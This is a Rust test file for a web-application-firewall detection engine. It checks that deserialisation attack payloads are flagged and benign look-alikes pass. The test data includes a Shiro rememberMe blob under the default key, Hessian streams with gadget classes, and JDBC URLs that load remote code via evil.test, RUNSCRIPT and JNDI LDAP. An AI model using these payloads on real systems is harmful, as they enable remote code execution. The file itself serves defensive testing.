//! Product and CVE payloads (#117): each with its attack shape and a benign
//! look-alike.

use wafi_semantic::{Config, Engine, Language, Tier};

fn engine() -> Engine {
    Engine::new(Config::default().with_decode())
}

/// The expected High finding is among the value's findings (another language
/// may find the same value first).
fn assert_found(value: &[u8], construct: &str) {
    let report = engine().inspect(value);
    assert!(
        report
            .findings
            .iter()
            .any(|d| d.finding.construct == construct && d.finding.tier == Tier::High),
        "{:?}: {:?}",
        String::from_utf8_lossy(value),
        report.findings
    );
}

fn assert_clean(value: &[u8]) {
    let got = engine().detect(value);
    assert!(
        got.is_none(),
        "{:?}: {got:?}",
        String::from_utf8_lossy(value)
    );
}

/// An IV and a serialized Java object encrypted with Shiro's default key
/// (`openssl enc -aes-128-cbc`).
const SHIRO_DEFAULT: &str = "EBESExQVFhcYGRobHB0eHyaK3W6Yxb73mMCBO2a0OvHyKw+EMI/PkcFlvFH5RceTWaUESNhoIQSgP1m+KhunJjT3ta6v11DeES5+psKepGY=";

#[test]
fn shiro_remember_me_under_a_published_key() {
    assert_found(SHIRO_DEFAULT.as_bytes(), "deser.shiro_remember_me");
    // As a cookie value sends it, percent-encoded.
    let encoded = SHIRO_DEFAULT.replace('+', "%2B").replace('=', "%3D");
    assert_found(encoded.as_bytes(), "deser.shiro_remember_me");
    for benign in [
        // The same object under a key of the application's own.
        "EBESExQVFhcYGRobHB0eHy06WnbvxwMsb0Y9HAhrgzU8dPfswjwONRX7UtGvoctRdhmL8aWDk1tgCedbkZujnaBGncCW78B7anxflQqIigU=",
        // The default key over something that is no serialization stream.
        "EBESExQVFhcYGRobHB0eHxfJx7sESw4WJfXwjeOI6RoN5/ohITgQMg4Xqlznu6fF4zlfcjrI0AujQDWIB3Jzqa28CIsv3OTMuELX8wTJ+dA=",
    ] {
        assert_clean(benign.as_bytes());
    }
}

#[test]
fn hessian_calls_with_gadget_classes() {
    let call = |class: &str| {
        let mut v = b"c\x01\x00m\x00\x04test".to_vec();
        v.extend_from_slice(b"Mt\x00");
        v.push(class.len() as u8);
        v.extend_from_slice(class.as_bytes());
        v.extend_from_slice(b"S\x00\x01xzz");
        v
    };
    for class in [
        "org.apache.xbean.naming.context.ContextUtil",
        "com.caucho.naming.QName",
        "javax.swing.UIDefaults",
        "com.rometools.rome.feed.impl.EqualsBean",
        "com.sun.rowset.JdbcRowSetImpl",
    ] {
        assert_found(&call(class), "deser.hessian_gadget");
    }
    assert_clean(&call("com.example.api.Order"));
    // The class name alone, not in a Hessian stream.
    assert_clean(b"javax.swing.UIDefaults is a Swing table of defaults");
}

#[test]
fn jdbc_urls_with_gadget_options() {
    for url in [
        "jdbc:mysql://10.0.0.9:3306/test?autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor",
        "jdbc:mysql://evil.test/x?allowLoadLocalInfile=true&allowUrlInLocalInfile=true",
        "jdbc:mysql://(host=evil.test,port=3306,autoDeserialize=yes)/x",
        "jdbc:postgresql://db/x?socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext&socketFactoryArg=http://evil.test/p.xml",
        "jdbc:postgresql://127.0.0.1:5432/x?loggerLevel=DEBUG&loggerFile=../webapps/ROOT/x.jsp",
        "jdbc:h2:mem:test;TRACE_LEVEL_SYSTEM_OUT=3;INIT=RUNSCRIPT FROM 'http://127.0.0.1:8000/poc.sql'",
        "jdbc:h2:mem:test;MODE=MSSQLServer;init=CREATE TRIGGER x BEFORE SELECT ON INFORMATION_SCHEMA.TABLES AS $$//javascript",
        "jdbc:db2://127.0.0.1:50000/db:clientRerouteServerListJNDIName=ldap://evil.test/a;",
        "JDBC:JCR:JNDI:ldap://evil.test/a",
        "jdbc:derby:db;startMaster=true;slaveHost=evil.test",
    ] {
        assert_found(url.as_bytes(), "deser.jdbc_url_gadget");
    }
    for benign in [
        "jdbc:mysql://db:3306/app?useSSL=false&serverTimezone=UTC&allowLoadLocalInfile=false",
        "jdbc:postgresql://db/app?sslmode=require&sslfactory=org.postgresql.ssl.NonValidatingFactory",
        "jdbc:h2:mem:testdb;DB_CLOSE_DELAY=-1;INIT=CREATE SCHEMA IF NOT EXISTS app",
        "jdbc:mysql://db/app?queryInterceptors=brave.mysql8.TracingQueryInterceptor",
        "jdbc:sqlserver://db:1433;databaseName=app;encrypt=true",
        "Set autoDeserialize=true only for trusted servers (the jdbc: URL docs).",
    ] {
        assert_clean(benign.as_bytes());
    }
}

/// The new shapes are deserialisation findings, so the `deser` language
/// covers them.
#[test]
fn product_payloads_are_deserialisation_findings() {
    let report = engine().inspect(b"jdbc:mysql://evil.test/x?autoDeserialize=true");
    assert!(
        report
            .findings
            .iter()
            .any(|d| d.language == Language::Deser)
    );
}
